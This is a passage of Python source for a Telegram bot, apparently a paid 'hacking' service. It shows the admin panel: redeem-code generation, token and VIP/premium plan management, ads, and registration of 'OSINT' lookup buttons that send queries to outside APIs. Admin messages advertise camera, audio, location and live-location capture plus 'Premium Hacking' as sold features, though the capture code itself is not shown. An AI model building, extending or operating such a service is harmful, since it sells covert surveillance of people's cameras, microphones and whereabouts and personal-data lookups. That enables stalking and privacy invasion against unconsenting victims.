        base = datetime.now()
        if user.get("premium_expiry"):
            try:
                old = datetime.strptime(user["premium_expiry"], "%Y-%m-%d %H:%M:%S")
                if old > base:
                    base = old
            except Exception:
                pass
        user["premium_expiry"] = (base + timedelta(days=d)).strftime("%Y-%m-%d %H:%M:%S")
        _add_history(user, f"redeem_prem_{d}d", 0)
        res = f"🔥 Premium {d}d!"
    else:
        d = rc["days"]
        user["plan"] = "unlimited"
        user["expiry"] = (datetime.now() + timedelta(days=d)).strftime("%Y-%m-%d %H:%M:%S")
        _add_history(user, f"redeem_vip_{d}d", 0)
        res = f"👑 VIP {d}d!"
    rc["used_by"].append(uid)
    rc["uses_left"] -= 1
    if rc["uses_left"] <= 0:
        del db["redeem_codes"][code]
    save_db(db)
    bot.reply_to(message, f"<blockquote>{res}\n💰 {user.get('tokens', 0)}\n{DEV_TAG}</blockquote>")

# ============================================================
# ADMIN PANEL
# ============================================================
def _is_admin(uid):
    return int(uid) == ADMIN_ID

@bot.message_handler(func=lambda m: m.text == BTN_ADMIN)
def admin_panel_open(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    mode_str = "🟢 BASIC FREE (1-Click Active)" if db["settings"].get("free_mode", False) else "🔴 PAID MODE (Default)"
    bot.send_message(
        message.chat.id,
        f"<blockquote>⚙️ Admin Panel\nMode: <b>{mode_str}</b>\n{DEV_TAG}</blockquote>",
        reply_markup=get_admin_menu()
    )

@bot.message_handler(func=lambda m: m.text == BTN_ONE_CLICK_FREE)
def admin_one_click_free(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    cur = bool(db["settings"].get("free_mode", False))
    new_state = not cur
    db["settings"]["free_mode"] = new_state
    save_db(db)
    if new_state:
        status_msg = "🟢 <b>1-CLICK BASIC FREE MODE ON!</b>\nCamera, Audio, Location & Live Location ab <b>FREE</b> hain. (Premium Hacking paid hi rahega)"
    else:
        status_msg = "🔴 <b>1-CLICK PAID MODE ON!</b>\nSabhi features wapas <b>PAID</b> ho gaye hain."
    bot.send_message(message.chat.id, f"<blockquote>{status_msg}\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_FORCE_JOIN)
def admin_force_join_menu(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    channels = db.get("force_join", [])
    enabled = db["settings"].get("force_join_enabled", True)
    status = "🟢 ON" if enabled else "🔴 OFF"
    text = (f"<blockquote>🔒 <b>Force Join Settings</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"Status: <b>{status}</b>\n"
            f"Total Channels: <b>{len(channels)}</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"Neeche se option choose karein:\n{DEV_TAG}</blockquote>")
    bot.send_message(message.chat.id, text, reply_markup=get_force_join_menu())

@bot.message_handler(func=lambda m: m.text == BTN_BACK_ADMIN_MENU)
def back_to_admin_menu(message):
    if not _is_admin(message.from_user.id):
        return
    bot.send_message(message.chat.id, f"<blockquote>⚙️ Admin Panel\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

def _build_toggle_features_markup(db):
    pub = db["settings"]["feature_public"]
    osint_map = {ob.get("key"): ob.get("name") for ob in db["settings"].get("osint_buttons", []) if ob.get("key")}
    mk = types.InlineKeyboardMarkup(row_width=1)
    for k, v in pub.items():
        state = "🟢 PUBLIC" if v else "🔴 PRIVATE"
        label = f"{osint_map[k]} ({k.upper()})" if k in osint_map else k.upper()
        mk.add(types.InlineKeyboardButton(f"{label}: {state}", callback_data=f"toggle_feat:{k}"))
    mk.add(types.InlineKeyboardButton("🔙 Back", callback_data="back_to_admin_panel"))
    return mk

@bot.message_handler(func=lambda m: m.text == BTN_TOGGLE_BTNS)
def admin_toggle_btns_menu(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    mk = _build_toggle_features_markup(db)
    bot.send_message(message.chat.id, f"<blockquote>🎛 Toggle Features\n{DEV_TAG}</blockquote>", reply_markup=mk)

@bot.callback_query_handler(func=lambda c: c.data == "back_to_admin_panel")
def back_to_admin_panel_cb(call):
    if not _is_admin(call.from_user.id):
        return
    bot.answer_callback_query(call.id)
    bot.send_message(call.message.chat.id, f"<blockquote>⚙️ Admin Panel\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.callback_query_handler(func=lambda c: c.data.startswith("toggle_feat:"))
def toggle_feat_cb(call):
    if not _is_admin(call.from_user.id):
        return
    feat = call.data.split(":", 1)[1]
    db = load_db()
    pub = db["settings"]["feature_public"]
    pub[feat] = not pub.get(feat, True)
    save_db(db)
    mk = _build_toggle_features_markup(db)
    try:
        bot.edit_message_reply_markup(call.message.chat.id, call.message.message_id, reply_markup=mk)
    except Exception:
        pass
    bot.answer_callback_query(call.id, f"{feat} toggled!")

def _save_new_osint_tool(btn_name, api_url):
    db = load_db()
    osint_list = db["settings"].setdefault("osint_buttons", [])
    if any(x.get("name") == btn_name for x in osint_list):
        return None
    oid = uuid.uuid4().hex[:6]
    okey = f"osint_{oid}"
    item = {
        "id": oid,
        "key": okey,
        "name": btn_name,
        "api_url": api_url
    }
    osint_list.append(item)
    db["settings"].setdefault("command_tokens", {})[okey] = 10
    db["settings"].setdefault("feature_public", {})[okey] = True
    save_db(db)
    return item

@bot.message_handler(func=lambda m: m.text == BTN_ADD_OSINT)
def admin_add_osint(message):
    if not _is_admin(message.from_user.id):
        return
    msg = bot.send_message(
        message.chat.id,
        f"<blockquote>➕ <b>Add OSINT Tool</b>\n\n"
        f"Step 1: Button ka naam bhejein (jo menu me dikhega):\n"
        f"Example: <code>🔍 Vehicle Info</code>\n\n"
        f"<i>(Ya ek saath bhejein:</i> <code>🔍 Vehicle Info | https://hunter-ayush.vercel.app/?query={{}}</code><i>)</i>\n{DEV_TAG}</blockquote>",
        reply_markup=types.ReplyKeyboardRemove()
    )
    bot.register_next_step_handler(msg, process_add_osint_name)

def process_add_osint_name(message):
    if _is_nav_or_menu_text(message.text):
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    raw = (message.text or "").strip()
    if not raw:
        bot.send_message(message.chat.id, f"<blockquote>❌ Valid naam bhejein.\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
        return

    # Support one-line format: Button Name | API_URL
    if "|" in raw:
        parts = [p.strip() for p in raw.split("|", 1)]
        btn_name, api_url = parts[0], parts[1]
        if not btn_name or not api_url.startswith(("http://", "https://")):
            bot.send_message(
                message.chat.id,
                f"<blockquote>❌ Invalid format! Example:\n<code>🔍 Vehicle Info | https://hunter-ayush.vercel.app/?query={{}}</code>\n{DEV_TAG}</blockquote>",
                reply_markup=get_admin_menu()
            )
            return
        created = _save_new_osint_tool(btn_name, api_url)
        if not created:
            bot.send_message(message.chat.id, f"<blockquote>⚠️ Ye OSINT button pehle se मौजूद hai.\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
            return
        bot.send_message(
            message.chat.id,
            f"<blockquote>✅ <b>OSINT Added Successfully!</b>\n"
            f"🔘 Button: <b>{html.escape(btn_name)}</b>\n"
            f"🔗 API: <code>{html.escape(api_url)}</code>\n"
            f"🪙 Default Cost: 10 tokens (<code>{created['key']}</code>)\n{DEV_TAG}</blockquote>",
            reply_markup=get_admin_menu()
        )
        return

    btn_name = raw
    db = load_db()
    if any(x.get("name") == btn_name for x in db["settings"].get("osint_buttons", [])):
        bot.send_message(message.chat.id, f"<blockquote>⚠️ Ye OSINT button pehle se मौजूद hai.\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
        return

    msg = bot.send_message(
        message.chat.id,
        f"<blockquote>🔗 <b>Step 2: OSINT API URL</b>\n\n"
        f"Ab API URL bhejein (jahan <code>{{}}</code> ki jagah user ka search query jayega):\n"
        f"Example: <code>https://hunter-ayush.vercel.app/?query={{}}</code>\n{DEV_TAG}</blockquote>"
    )
    bot.register_next_step_handler(msg, process_add_osint_url, btn_name)

def process_add_osint_url(message, btn_name):
    if _is_nav_or_menu_text(message.text):
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    api_url = (message.text or "").strip()
    if not api_url.startswith(("http://", "https://")):
        bot.send_message(
            message.chat.id,
            f"<blockquote>❌ Invalid API URL! Link <code>http://</code> ya <code>https://</code> se start hona chahiye.\n{DEV_TAG}</blockquote>",
            reply_markup=get_admin_menu()
        )
        return
    created = _save_new_osint_tool(btn_name, api_url)
    if not created:
        bot.send_message(message.chat.id, f"<blockquote>⚠️ Ye OSINT button pehle se मौजूद hai.\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
        return
    bot.send_message(
        message.chat.id,
        f"<blockquote>✅ <b>OSINT Added Successfully!</b>\n"
        f"🔘 Button: <b>{html.escape(btn_name)}</b>\n"
        f"🔗 API: <code>{html.escape(api_url)}</code>\n"
        f"🪙 Default Cost: 10 tokens (<code>{created['key']}</code>)\n{DEV_TAG}</blockquote>",
        reply_markup=get_admin_menu()
    )

@bot.message_handler(func=lambda m: m.text == BTN_REMOVE_OSINT)
def admin_remove_osint(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    osint_list = db["settings"].get("osint_buttons", [])
    if not osint_list:
        bot.send_message(message.chat.id, f"<blockquote>❌ Koi OSINT tool added nahi hai.\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
        return
    mk = types.InlineKeyboardMarkup(row_width=1)
    for ob in osint_list:
        mk.add(types.InlineKeyboardButton(f"🗑 {ob.get('name')}", callback_data=f"del_osint:{ob.get('id')}"))
    bot.send_message(message.chat.id, f"<blockquote>🗑 Delete karne ke liye OSINT select karein:\n{DEV_TAG}</blockquote>", reply_markup=mk)

@bot.callback_query_handler(func=lambda c: c.data.startswith("del_osint:"))
def del_osint_callback(call):
    if not _is_admin(call.from_user.id):
        return
    oid = call.data.split(":", 1)[1]
    db = load_db()
    osint_list = db["settings"].get("osint_buttons", [])
    removed_name = ""
    removed_key = ""
    new_list = []
    for ob in osint_list:
        if str(ob.get("id")) == str(oid):
            removed_name = ob.get("name", "")
            removed_key = ob.get("key", "")
        else:
            new_list.append(ob)
    db["settings"]["osint_buttons"] = new_list
    if removed_key:
        db["settings"].get("command_tokens", {}).pop(removed_key, None)
        db["settings"].get("feature_public", {}).pop(removed_key, None)
    save_db(db)
    bot.answer_callback_query(call.id, "Removed")
    try:
        bot.delete_message(call.message.chat.id, call.message.message_id)
    except Exception:
        pass
    bot.send_message(
        call.message.chat.id,
        f"<blockquote>✅ OSINT Removed: <b>{html.escape(removed_name)}</b>\n{DEV_TAG}</blockquote>",
        reply_markup=get_admin_menu()
    )

@bot.message_handler(func=lambda m: m.text == BTN_SET_DISCOUNT)
def admin_set_discount(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    cur = db["settings"].get("discount_rate", 0)
    msg = bot.send_message(message.chat.id, f"<blockquote>Discount % (current: {cur}):\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_set_discount_apply)

def admin_set_discount_apply(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    try:
        v = int((message.text or "").strip())
        if v < 0 or v > 100:
            raise ValueError
        db = load_db()
        db["settings"]["discount_rate"] = v
        save_db(db)
        bot.send_message(message.chat.id, f"<blockquote>✅ {v}%\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
    except ValueError:
        bot.send_message(message.chat.id, f"<blockquote>❌ 0-100!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_SET_TOKENS_CMD)
def admin_set_tokens_cmd(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    costs = db["settings"].get("command_tokens", {})
    osint_map = {ob.get("key"): ob.get("name") for ob in db["settings"].get("osint_buttons", []) if ob.get("key")}
    text = "🪙 <b>Costs</b>\n"
    for k, v in costs.items():
        if k in osint_map:
            text += f"• <code>{k}</code> ({html.escape(osint_map[k])}): <b>{v}</b>\n"
        else:
            text += f"• <code>{k}</code>: <b>{v}</b>\n"
    text += "\nFormat: <code>cmd_key new_cost</code>"
    msg = bot.send_message(message.chat.id, f"<blockquote>{text}\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_set_tokens_cmd_apply)

def admin_set_tokens_cmd_apply(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    try:
        parts = (message.text or "").strip().split()
        k, c = parts[0], int(parts[1])
        if c < 0:
            raise ValueError
        db = load_db()
        db["settings"]["command_tokens"][k] = c
        save_db(db)
        bot.send_message(message.chat.id, f"<blockquote>✅ {html.escape(k)}={c}\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
    except Exception:
        bot.send_message(message.chat.id, f"<blockquote>❌ Format: <code>camera 3</code>\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_BOT_AD)
def admin_bot_ad_menu(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    ad = db["settings"].get("ad_bot")
    status = "Active ✅" if (ad and ad.get("active")) else "Inactive ❌"
    bot.send_message(
        message.chat.id,
        f"<blockquote>📢 <b>Bot Ad</b>\nStatus: <b>{status}</b>\n"
        f"Current: {html.escape(str(ad.get('name'))) if ad else 'None'}\n\n"
        f"• <code>/setad Name | url</code>\n• <code>/removead</code>\n{DEV_TAG}</blockquote>"
    )

@bot.message_handler(commands=['setad'])
def cmd_setad(message):
    if not _is_admin(message.from_user.id):
        return
    try:
        raw = message.text.split(None, 1)[1]
        n, l = [x.strip() for x in raw.split("|", 1)]
        db = load_db()
        db["settings"]["ad_bot"] = {"name": n, "link": l, "active": True}
        save_db(db)
        bot.reply_to(message, f"<blockquote>✅ {html.escape(n)} → {html.escape(l)}\n{DEV_TAG}</blockquote>")
    except Exception:
        bot.reply_to(message, f"<blockquote>❌ <code>/setad Name | url</code>\n{DEV_TAG}</blockquote>")

@bot.message_handler(commands=['removead'])
def cmd_removead(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    if "ad_bot" in db["settings"]:
        db["settings"]["ad_bot"]["active"] = False
        save_db(db)
    bot.reply_to(message, f"<blockquote>✅ Ad disabled\n{DEV_TAG}</blockquote>")

@bot.message_handler(func=lambda m: m.text == BTN_USER_ACTIVITY)
def admin_user_activity(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    users = db.get("users", {})
    text = f"<blockquote>👥 <b>Total Users: {len(users)}</b>\n━━━━━━━━━━━━━━━━━━━━\n"
    for uid, data in list(users.items())[-15:]:
        text += f"• <b>{html.escape(str(data.get('name', 'N/A')))}</b> | <code>{uid}</code> | {html.escape(str(data.get('username', 'N/A')))}\n"
    text += f"\n{DEV_TAG}</blockquote>"
    bot.send_message(message.chat.id, text)

@bot.message_handler(func=lambda m: m.text == BTN_USER_PLAN)
def admin_user_plan(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    users = db.get("users", {})
    text = "<blockquote>📋 <b>Plans</b>\n"
    now = datetime.now()
    for uid, d in list(users.items())[-20:]:
        plan = d.get("plan", "free")
        exp = d.get("expiry")
        tk = d.get("tokens", 0)
        prem = ""
        if d.get("premium_expiry"):
            try:
                if datetime.strptime(d["premium_expiry"], "%Y-%m-%d %H:%M:%S") > now:
                    prem = "🔥P"
            except Exception:
                pass
        if int(uid) == ADMIN_ID:
            s = "👑 Admin"
        elif plan == "unlimited" and exp:
            try:
                e = datetime.strptime(exp, "%Y-%m-%d %H:%M:%S")
                s = f"👑 VIP ({max(1, (e - now).days + 1)}d) {prem}" if now < e else f"⚠️ | {tk} {prem}"
            except Exception:
                s = f"⚠️ | {tk} {prem}"
        elif tk > 0:
            s = f"🪙 {tk} {prem}"
        else:
            s = f"❌ {prem}"
        text += f"• {html.escape(str(d.get('name', 'N/A')))} | <code>{uid}</code> | {s}\n"
    text += f"{DEV_TAG}</blockquote>"
    bot.send_message(message.chat.id, text)

@bot.message_handler(func=lambda m: m.text == BTN_ACTIVATE_PLAN)
def admin_activate_info(message):
    if not _is_admin(message.from_user.id):
        return
    text = (
        f"<blockquote>⚡ <b>Admin Commands</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"<b>1. Add / Set Plans:</b>\n"
        f"• <code>/setpremium UID DAYS</code> (Premium + VIP)\n"
        f"• <code>/setvip UID DAYS</code> (Only VIP)\n"
        f"• <code>/addtokens UID AMOUNT</code> (Add Tokens)\n\n"
        f"<b>2. Remove Plans:</b>\n"
        f"• <code>/removepremium UID</code>\n"
        f"• <code>/removevip UID</code>\n"
        f"• <code>/removetokens UID</code>\n\n"
        f"<b>3. Stats:</b>\n"
        f"• <code>/activeusers</code> (Active plans list)\n"
        f"{DEV_TAG}</blockquote>"
    )
    bot.send_message(message.chat.id, text)

@bot.message_handler(func=lambda m: m.text == BTN_GEN_REDEEM)
def admin_gen_redeem(message):
    if not _is_admin(message.from_user.id):
        return
    mk = types.ReplyKeyboardMarkup(resize_keyboard=True).add(
        kbtn("Normal", "primary"), kbtn("VIP", "success"), kbtn("Premium", "danger")
    )
    bot.send_message(message.chat.id, f"<blockquote>Type:\n1. Normal (Tokens)\n2. VIP\n3. Premium\n{DEV_TAG}</blockquote>", reply_markup=mk)

@bot.message_handler(func=lambda m: m.text == "Premium" and int(m.from_user.id) == ADMIN_ID)
def admin_prem_users(message):
    msg = bot.send_message(message.chat.id, f"<blockquote>Users?\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_prem_days)

def admin_prem_days(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    try:
        uc = int((message.text or "").strip())
        msg = bot.send_message(message.chat.id, f"<blockquote>Days?\n{DEV_TAG}</blockquote>")
        bot.register_next_step_handler(msg, admin_prem_create, uc)
    except ValueError:
        bot.send_message(message.chat.id, f"<blockquote>❌ Number!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

def admin_prem_create(message, uc):
    try:
        dc = int((message.text or "").strip())
        code = "PREM-" + ''.join(random.choices(string.ascii_uppercase + string.digits, k=8))
        db = load_db()
        db["redeem_codes"][code] = {"type": "premium", "days": dc, "uses_left": uc, "used_by": [], "note": "Premium"}
        save_db(db)
        bot.send_message(message.chat.id, f"<blockquote>🔥 <code>{code}</code>\n{uc} users | {dc} days Premium\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
    except ValueError:
        bot.send_message(message.chat.id, f"<blockquote>❌ Invalid!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == "Normal" and int(m.from_user.id) == ADMIN_ID)
def admin_normal_users(message):
    msg = bot.send_message(message.chat.id, f"<blockquote>Users?\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_normal_tokens)

def admin_normal_tokens(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    try:
        uc = int((message.text or "").strip())
        msg = bot.send_message(message.chat.id, f"<blockquote>Tokens per user?\n{DEV_TAG}</blockquote>")
        bot.register_next_step_handler(msg, admin_normal_create, uc)
    except ValueError:
        bot.send_message(message.chat.id, f"<blockquote>❌ Number!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

def admin_normal_create(message, uc):
    try:
        tc = int((message.text or "").strip())
        code = "AYUSH-" + ''.join(random.choices(string.ascii_uppercase + string.digits, k=8))
        db = load_db()
        db["redeem_codes"][code] = {"type": "token", "value": tc, "uses_left": uc, "used_by": [], "note": "Normal"}
        save_db(db)
        bot.send_message(message.chat.id, f"<blockquote>🎟 <code>{code}</code>\n{uc} users | {tc} tokens\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
    except ValueError:
        bot.send_message(message.chat.id, f"<blockquote>❌ Invalid!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == "VIP" and int(m.from_user.id) == ADMIN_ID)
def admin_vip_users(message):
    msg = bot.send_message(message.chat.id, f"<blockquote>Users?\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_vip_days)

def admin_vip_days(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    try:
        uc = int((message.text or "").strip())
        msg = bot.send_message(message.chat.id, f"<blockquote>Days?\n{DEV_TAG}</blockquote>")
        bot.register_next_step_handler(msg, admin_vip_create, uc)
    except ValueError:
        bot.send_message(message.chat.id, f"<blockquote>❌ Number!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

def admin_vip_create(message, uc):
    try:
        dc = int((message.text or "").strip())
        code = "AYUSH-" + ''.join(random.choices(string.ascii_uppercase + string.digits, k=8))
        db = load_db()
        db["redeem_codes"][code] = {"type": "unlimited", "days": dc, "uses_left": uc, "used_by": [], "note": "VIP"}
        save_db(db)
        bot.send_message(message.chat.id, f"<blockquote>👑 <code>{code}</code>\n{uc} users | {dc} days\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
    except ValueError:
        bot.send_message(message.chat.id, f"<blockquote>❌ Invalid!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_ADD_ALL)
def admin_add_all(message):
    if not _is_admin(message.from_user.id):
        return
    msg = bot.send_message(message.chat.id, f"<blockquote>Tokens to add:\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_add_all_apply)

def admin_add_all_apply(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    try:
        t = int((message.text or "").strip())
        if t <= 0:
            raise ValueError
        db = load_db()
        c = 0
        for uid in db["users"]:
            db["users"][uid]["tokens"] = db["users"][uid].get("tokens", 0) + t
            _add_history(db["users"][uid], "admin_add_all", t)
            c += 1
        save_db(db)
        bot.send_message(message.chat.id, f"<blockquote>✅ +{t} to {c} users!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
    except ValueError:
        bot.send_message(message.chat.id, f"<blockquote>❌ Invalid!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_DEDUCT_ALL)
def admin_deduct_all(message):
    if not _is_admin(message.from_user.id):
        return
    msg = bot.send_message(message.chat.id, f"<blockquote>Tokens to deduct:\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_deduct_all_apply)

def admin_deduct_all_apply(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    try:
        t = int((message.text or "").strip())
        if t <= 0:
            raise ValueError
        db = load_db()
        c = 0
        for uid in db["users"]:
            cur = db["users"][uid].get("tokens", 0)
            db["users"][uid]["tokens"] = max(0, cur - t)
            _add_history(db["users"][uid], "admin_deduct_all", -t)
            c += 1
        save_db(db)
        bot.send_message(message.chat.id, f"<blockquote>✅ -{t} from {c} users!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
    except ValueError:
        bot.send_message(message.chat.id, f"<blockquote>❌ Invalid!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_ADD_ONE)
def admin_add_one(message):
    if not _is_admin(message.from_user.id):
        return
    msg = bot.send_message(message.chat.id, f"<blockquote>Format: <code>UID TOKENS</code>\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_add_one_apply)

def admin_add_one_apply(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    try:
        parts = (message.text or "").split()
        uid, t = parts[0], int(parts[1])
        if t <= 0:
            raise ValueError
        db = load_db()
        if uid not in db["users"]:
            raise KeyError
        db["users"][uid]["tokens"] = db["users"][uid].get("tokens", 0) + t
        _add_history(db["users"][uid], "admin_add", t)
        save_db(db)
        bot.send_message(message.chat.id, f"<blockquote>✅ {uid} +{t}\n💰 {db['users'][uid]['tokens']}\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
    except KeyError:
        bot.send_message(message.chat.id, f"<blockquote>❌ Not found!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
    except Exception:
        bot.send_message(message.chat.id, f"<blockquote>❌ Format: <code>UID TOKENS</code>\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_DEDUCT_ONE)
def admin_deduct_one(message):
    if not _is_admin(message.from_user.id):
        return
    msg = bot.send_message(message.chat.id, f"<blockquote>Format: <code>UID TOKENS</code>\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_deduct_one_apply)

def admin_deduct_one_apply(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    try:
        parts = (message.text or "").split()
        uid, t = parts[0], int(parts[1])
        if t <= 0:
            raise ValueError
        db = load_db()
        if uid not in db["users"]:
            raise KeyError
        cur = db["users"][uid].get("tokens", 0)
        db["users"][uid]["tokens"] = max(0, cur - t)
        _add_history(db["users"][uid], "admin_deduct", -t)
        save_db(db)
        bot.send_message(message.chat.id, f"<blockquote>✅ {uid} -{t}\n💰 {db['users'][uid]['tokens']}\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
    except KeyError:
        bot.send_message(message.chat.id, f"<blockquote>❌ Not found!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
    except Exception:
        bot.send_message(message.chat.id, f"<blockquote>❌ Format: <code>UID TOKENS</code>\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_CHECK_USER)
def admin_check_user(message):
    if not _is_admin(message.from_user.id):
        return
    msg = bot.send_message(message.chat.id, f"<blockquote>UID:\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_check_apply)

def admin_check_apply(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    uid = (message.text or "").strip()
    db = load_db()
    u = db["users"].get(uid)
    if not u:
        bot.send_message(message.chat.id, f"<blockquote>❌ Not found!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
        return
    prem = u.get("premium_expiry") or "N/A"
    text = (f"<blockquote>👤 <b>User</b>\n{html.escape(str(u.get('name', 'N/A')))}\n{html.escape(str(u.get('username', 'N/A')))}\n"
            f"<code>{uid}</code>\n🪙 {u.get('tokens', 0)}\n📦 {u.get('plan', 'free')}\n"
            f"🔥 Premium Expiry: {prem}\n🚫 {u.get('banned')}\n"
            f"👥 Refs: {len(u.get('referrals', []))}\n{DEV_TAG}</blockquote>")
    bot.send_message(message.chat.id, text, reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_RESET_USER)
def admin_reset_user(message):
    if not _is_admin(message.from_user.id):
        return
    msg = bot.send_message(message.chat.id, f"<blockquote>UID:\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_reset_apply)

def admin_reset_apply(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    uid = (message.text or "").strip()
    db = load_db()
    if uid not in db["users"]:
        bot.send_message(message.chat.id, f"<blockquote>❌ Not found!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
        return
    db["users"][uid].update({"tokens": 0, "plan": "free", "expiry": None, "premium_expiry": None, "banned": False})
    save_db(db)
    bot.send_message(message.chat.id, f"<blockquote>♻️ Reset: {uid}\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_CODES_LIST)
def admin_codes_list(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    codes = db.get("redeem_codes", {})
    if not codes:
        bot.send_message(message.chat.id, f"<blockquote>No codes.\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
        return
    text = f"<blockquote>🎟 <b>Codes ({len(codes)})</b>\n"
    for code, d in list(codes.items())[:30]:
        if d.get("type") == "token":
            v = f"{d.get('value')} tokens"
        elif d.get("type") == "premium":
            v = f"Premium {d.get('days')}d"
        else:
            v = f"VIP {d.get('days')}d"
        text += f"<code>{code}</code> | {v} | {d.get('uses_left')}\n"
    text += f"{DEV_TAG}</blockquote>"
    bot.send_message(message.chat.id, text, reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_REVOKE_CODE)
